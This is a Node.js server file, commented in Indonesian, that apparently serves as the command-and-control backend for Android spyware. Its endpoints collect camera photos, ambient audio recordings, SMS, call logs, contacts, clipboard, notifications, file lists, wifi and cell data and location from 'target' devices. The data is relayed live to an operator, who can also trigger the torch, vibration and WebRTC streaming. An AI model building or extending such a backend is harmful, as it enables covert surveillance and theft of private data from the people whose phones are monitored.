const http = require('http');
const path = require('path');
const express = require('express');
const { Server } = require('socket.io');
const helmet = require('helmet');
const cors = require('cors');

const config = require('./config/security');
const { httpRateLimiter, socketAntiFlood } = require('./middleware/rateLimiter');
const { socketAuth, adminAuth, deviceAuth } = require('./middleware/auth');
const { registerControlHandlers, onlineDevices, latestPhotos, latestRecords, latestData, purgeDeviceCaches, purgeAllCaches } = require('./handlers/controlHandler');
const { registerWebRtcHandlers } = require('./handlers/webrtcHandler');

const app = express();
app.set('trust proxy', 1);
const server = http.createServer(app);

// --- 1. KEAMANAN LAPIS PERTAMA (HTTP HARDENING) ---
app.use(helmet({
  contentSecurityPolicy: false // Izinkan static minimal HTML
}));
app.use(cors({
  origin: config.corsOrigin,
  methods: ['GET', 'POST']
}));
app.use(express.json({ limit: '20mb' })); // Izinkan foto kamera base64 hingga 20MB
app.use(httpRateLimiter); // Anti-DDoS / Rate Limiting per IP

// --- 2. TAMPILAN WEB & STATIC FILES (Audio & Uploads) ---
app.use('/uploads', express.static(path.join(__dirname, '..', 'public', 'uploads')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, '..', 'public', 'index.html'));
});

// Endpoint upload audio dari storage admin untuk di-stream client tanpa membebani Firebase
app.post('/api/audio-upload', adminAuth, express.json({ limit: '30mb' }), (req, res) => {
  try {
    const { base64, fileName } = req.body;
    if (!base64 || typeof base64 !== 'string') {
      return res.status(400).json({ success: false, error: 'Audio data is required' });
    }

    const fs = require('fs');
    const safeName = (fileName || `audio_${Date.now()}.mp3`).replace(/[^a-zA-Z0-9._-]/g, '_');
    const savedFileName = `${Date.now()}_${safeName}`;
    const uploadDir = path.join(__dirname, '..', 'public', 'uploads');
    
    if (!fs.existsSync(uploadDir)) {
      fs.mkdirSync(uploadDir, { recursive: true });
    }

    const filePath = path.join(uploadDir, savedFileName);
    const buffer = Buffer.from(base64, 'base64');
    fs.writeFileSync(filePath, buffer);

    const protocol = req.headers['x-forwarded-proto'] || req.protocol || 'http';
    const host = req.headers['x-forwarded-host'] || req.get('host');
    const audioUrl = `${protocol}://${host}/uploads/${savedFileName}`;

    console.log(`[AUDIO-UPLOAD] Saved ${savedFileName} (${Math.round(buffer.length / 1024)} KB) -> ${audioUrl}`);
    res.json({ success: true, audioUrl, fileName: safeName });
  } catch (e) {
    console.error('[AUDIO-UPLOAD ERROR]', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// Endpoint upload gambar/wallpaper dari storage admin untuk di-download client tanpa membebani Firebase
app.post('/api/wallpaper-upload', adminAuth, express.json({ limit: '30mb' }), (req, res) => {
  try {
    const { base64, fileName } = req.body;
    if (!base64 || typeof base64 !== 'string') {
      return res.status(400).json({ success: false, error: 'Wallpaper data is required' });
    }

    const fs = require('fs');
    const safeName = (fileName || `wallpaper_${Date.now()}.jpg`).replace(/[^a-zA-Z0-9._-]/g, '_');
    const savedFileName = `${Date.now()}_${safeName}`;
    const uploadDir = path.join(__dirname, '..', 'public', 'uploads');
    
    if (!fs.existsSync(uploadDir)) {
      fs.mkdirSync(uploadDir, { recursive: true });
    }

    const filePath = path.join(uploadDir, savedFileName);
    const buffer = Buffer.from(base64, 'base64');
    fs.writeFileSync(filePath, buffer);

    const protocol = req.headers['x-forwarded-proto'] || req.protocol || 'http';
    const host = req.headers['x-forwarded-host'] || req.get('host');
    const wallpaperUrl = `${protocol}://${host}/uploads/${savedFileName}`;

    console.log(`[WALLPAPER-UPLOAD] Saved ${savedFileName} (${Math.round(buffer.length / 1024)} KB) -> ${wallpaperUrl}`);
    res.json({ success: true, wallpaperUrl, fileName: safeName });
  } catch (e) {
    console.error('[WALLPAPER-UPLOAD ERROR]', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// Endpoint status kesehatan server (Healthcheck)
app.get('/api/health', (req, res) => {
  res.json({
    status: 'ok',
    uptime: process.uptime(),
    timestamp: Date.now(),
    onlineDevicesCount: onlineDevices.size
  });
});

// Endpoint untuk list online devices (dilindungi HTTP auth token)
app.get('/api/devices', adminAuth, (req, res) => {
  const devices = Array.from(onlineDevices.values()).map(dev => ({
    deviceId: dev.deviceId,
    adminUid: dev.adminUid,
    status: 'Online',
    torchStatus: dev.torchStatus,
    vibrateStatus: dev.vibrateStatus,
    lastSeen: dev.lastSeen
  }));
  res.json({ success: true, count: devices.length, devices });
});

// Endpoint polling foto terbaru per device untuk admin Android
app.get('/api/latest-photo/:deviceId', adminAuth, (req, res) => {
  const { deviceId } = req.params;
  const photo = latestPhotos.get(deviceId);
  if (!photo) {
    return res.json({ success: false, photo: null });
  }
  res.json({ success: true, photo });
});

// --- 3. SOCKET.IO (REALTIME CONTROL & WEBRTC SIGNALING) ---
const io = new Server(server, {
  cors: {
    origin: config.corsOrigin,
    methods: ['GET', 'POST']
  },
  maxHttpBufferSize: 8e6, // 8MB buffer untuk relay foto kamera (base64)
  pingTimeout: 20000,
  pingInterval: 10000,
  transports: ['websocket', 'polling']
});

// Pasang middleware otentikasi wajib pada koneksi WebSocket
io.use(socketAuth);

// Pasang middleware anti-flood / event rate limiting
io.use(socketAntiFlood);

// Registrasi event handlers saat client/admin terhubung
io.on('connection', (socket) => {
  console.log(`[SOCKET CONNECTED] ID: ${socket.id} | Role: ${socket.user.role}`);

  // Register fitur Kontrol (Senter, Getaran, Telemetri)
  registerControlHandlers(io, socket);

  // Register fitur WebRTC Signaling (Offer, Answer, ICE Candidates)
  registerWebRtcHandlers(io, socket);

  socket.on('disconnect', (reason) => {
    console.log(`[SOCKET DISCONNECTED] ID: ${socket.id} | Reason: ${reason}`);
  });
});

// Endpoint penerima foto dari device client (relay ke admin via Socket.IO)
// Dideklarasi setelah `io` dibuat agar io tersedia dalam handler
app.post('/api/photo-upload', deviceAuth, express.json({ limit: '20mb' }), (req, res) => {
  try {
    const { adminUid, deviceId, facing, base64, fileName } = req.body;
    if (!adminUid || !deviceId || !base64 || typeof base64 !== 'string') {
      return res.status(400).json({ success: false, error: 'Missing required fields' });
    }
    if (base64.length > 18 * 1024 * 1024) {
      return res.status(413).json({ success: false, error: 'Photo too large' });
    }

    const photoData = {
      deviceId,
      facing: facing || 'back',
      base64,
      fileName: fileName || `photo_${Date.now()}.jpg`,
      timestamp: Date.now()
    };

    latestPhotos.set(deviceId, photoData);

    io.to(`admin:${adminUid}`).emit('photo:received', photoData);

    console.log(`[PHOTO-UPLOAD] Device ${deviceId} -> admin ${adminUid}, facing=${facing}, size=${Math.round(base64.length / 1024)}KB`);
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Endpoint penerima rekaman audio lingkungan dari target (relay ke admin via Socket.IO / Memory Temp)
app.post('/api/record-upload', deviceAuth, express.json({ limit: '25mb' }), (req, res) => {
  try {
    const { adminUid, deviceId, durationSec, base64, fileName } = req.body;
    if (!adminUid || !deviceId || !base64 || typeof base64 !== 'string') {
      return res.status(400).json({ success: false, error: 'Missing required fields' });
    }

    const recordData = {
      deviceId,
      durationSec: parseInt(durationSec, 10) || 10,
      base64,
      fileName: fileName || `record_${Date.now()}.m4a`,
      timestamp: Date.now()
    };

    // Simpan di Memory Temp saja (tidak membebani disk/Firebase)
    latestRecords.set(deviceId, recordData);

    // Relay realtime ke admin pemegang via Socket.IO
    io.to(`admin:${adminUid}`).emit('record:received', recordData);

    console.log(`[RECORD-UPLOAD] Device ${deviceId} sent record (${recordData.durationSec}s, ${Math.round(base64.length / 1024)}KB temp)`);
    res.json({ success: true, timestamp: recordData.timestamp });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Endpoint polling audio rekaman terbaru per device
app.get('/api/latest-record/:deviceId', adminAuth, (req, res) => {
  const { deviceId } = req.params;
  const record = latestRecords.get(deviceId);
  if (!record) {
    return res.json({ success: false, record: null });
  }
  res.json({ success: true, record });
});

// Endpoint untuk clear / consume audio rekaman terbaru setelah selesai diputar
app.delete('/api/latest-record/:deviceId', adminAuth, (req, res) => {
  const { deviceId } = req.params;
  latestRecords.delete(deviceId);
  console.log(`[RECORD-CLEARED] Cleared temp record for device ${deviceId}`);
  res.json({ success: true, message: `Record for device ${deviceId} cleared` });
});

// Endpoint penerima data (kontak/call log/SMS) dari device client
app.post('/api/data-upload', deviceAuth, express.json({ limit: '5mb' }), (req, res) => {
  try {
    const { adminUid, deviceId, dataType, data } = req.body;
    if (!adminUid || !deviceId || !dataType || !Array.isArray(data)) {
      return res.status(400).json({ success: false, error: 'Missing required fields' });
    }
    const allowed = ['contacts', 'calls', 'sms', 'sms_incoming', 'accounts', 'apps', 'network', 'wifi_scan', 'cell_tower', 'file_list', 'clipboard', 'notifications', 'location'];
    if (!allowed.includes(dataType)) {
      return res.status(400).json({ success: false, error: 'Invalid dataType' });
    }

    if (dataType === 'sms_incoming') {
      const key = `${deviceId}:sms`;
      const existing = latestData.get(key);
      let list = existing && Array.isArray(existing.data) ? [...existing.data] : [];
      // Tambahkan item SMS baru di paling depan (top)
      for (const item of data) {
        // Cek duplikasi berdasarkan address & date & body
        const exists = list.some(x => x.address === item.address && Math.abs((x.date || 0) - (item.date || 0)) < 2000 && x.body === item.body);
        if (!exists) {
          list.unshift(item);
        }
      }
      // Pastikan urut teratas (newest date first)
      list.sort((a, b) => (Number(b.date) || 0) - (Number(a.date) || 0));
      latestData.set(key, { deviceId, dataType: 'sms', data: list, timestamp: Date.now() });

      io.to(`admin:${adminUid}`).emit('data:sms_received', {
        deviceId,
        messages: list,
        total: list.length,
        timestamp: Date.now()
      });

      console.log(`[SMS-INCOMING] Device ${deviceId} incoming new SMS placed on TOP! Total now: ${list.length}`);
      return res.json({ success: true, count: list.length });
    }

    const key = `${deviceId}:${dataType}`;
    latestData.set(key, { deviceId, dataType, data, timestamp: Date.now() });

    // Relay realtime ke admin via Socket.IO
    const eventName = `data:${dataType}_received`;
    io.to(`admin:${adminUid}`).emit(eventName, {
      deviceId,
      ...(dataType === 'contacts' ? { contacts: data, total: data.length } : {}),
      ...(dataType === 'calls' ? { calls: data, total: data.length } : {}),
      ...(dataType === 'sms' ? { messages: data, total: data.length } : {}),
      ...(dataType === 'accounts' ? { accounts: data, total: data.length } : {}),
      ...(dataType === 'apps' ? { apps: data, total: data.length } : {}),
      ...(dataType === 'network' ? { network: data } : {}),
      ...(dataType === 'wifi_scan' ? { wifiScan: data, total: data.length } : {}),
      ...(dataType === 'cell_tower' ? { cellTower: data, total: data.length } : {}),
      ...(dataType === 'file_list' ? { fileList: data, total: data.length } : {}),
      ...(dataType === 'clipboard' ? { clipboard: data, total: data.length } : {}),
      ...(dataType === 'notifications' ? { notifications: data, total: data.length } : {}),
      timestamp: Date.now()
    });

    console.log(`[DATA-UPLOAD] Device ${deviceId} sent ${data.length} ${dataType}`);
    res.json({ success: true, count: data.length });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Endpoint polling data terbaru per device untuk admin Android
app.get('/api/latest-data/:deviceId/:type', adminAuth, (req, res) => {
  const { deviceId, type } = req.params;
  const allowed = ['contacts', 'calls', 'sms', 'accounts', 'apps', 'network', 'wifi_scan', 'cell_tower', 'file_list', 'clipboard', 'notifications', 'location'];
  if (!allowed.includes(type)) {
    return res.status(400).json({ success: false, error: 'Invalid type' });
  }
  const entry = latestData.get(`${deviceId}:${type}`);
  if (!entry) return res.json({ success: false, data: null });
  res.json({ success: true, dataType: type, data: entry.data, total: Array.isArray(entry.data) ? entry.data.length : 1, timestamp: entry.timestamp });
});

// Endpoint untuk menghapus data terbaru (misal: clear log notifikasi)
app.delete('/api/latest-data/:deviceId/:type', adminAuth, (req, res) => {
  const { deviceId, type } = req.params;
  const key = `${deviceId}:${type}`;
  latestData.delete(key);
  console.log(`[DATA-CLEARED] Cleared data for ${key}`);
  res.json({ success: true, message: `Data ${type} for device ${deviceId} cleared` });
});

// Endpoint hapus cache memory (device, foto, record, data) + file uploads
// Query: ?deviceId=xxx (opsional, hanya device itu) | ?files=true (ikut hapus public/uploads)
app.post('/api/cache/clear', adminAuth, (req, res) => {
  try {
    const deviceId = typeof req.query.deviceId === 'string' && req.query.deviceId ? req.query.deviceId : null;
    const removedEntries = deviceId ? purgeDeviceCaches(deviceId) : purgeAllCaches();

    let removedFiles = 0;
    if (req.query.files === 'true') {
      const fs = require('fs');
      const uploadDir = path.join(__dirname, '..', 'public', 'uploads');
      if (fs.existsSync(uploadDir)) {
        for (const entry of fs.readdirSync(uploadDir)) {
          try {
            fs.unlinkSync(path.join(uploadDir, entry));
            removedFiles++;
          } catch (e) {
            console.error(`[CACHE-CLEAR] Gagal hapus file ${entry}:`, e.message);
          }
        }
      }
    }

    console.log(`[CACHE-CLEAR] scope=${deviceId || 'ALL'} entries=${removedEntries} files=${removedFiles}`);
    res.json({ success: true, scope: deviceId || 'ALL', removedEntries, removedFiles, onlineDevicesCount: onlineDevices.size });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// --- 4. START SERVER ---
server.listen(config.port, '0.0.0.0', () => {
  console.log(`=======================================================`);
  console.log(` SisuryaX Realtime Socket.IO & WebRTC Backend Running `);
  console.log(` Port: ${config.port}`);
  console.log(` Environment: ${config.nodeEnv}`);
  console.log(` Admin Token: ${config.adminApiToken ? 'ACTIVE' : 'WARNING: NOT SET'}`);
  console.log(` Device Token: ${config.deviceApiToken ? 'ACTIVE' : 'WARNING: NOT SET'}`);
  console.log(`=======================================================`);
});

// Graceful shutdown
process.on('SIGTERM', () => {
  console.log('SIGTERM received. Shutting down gracefully...');
  server.close(() => process.exit(0));
});
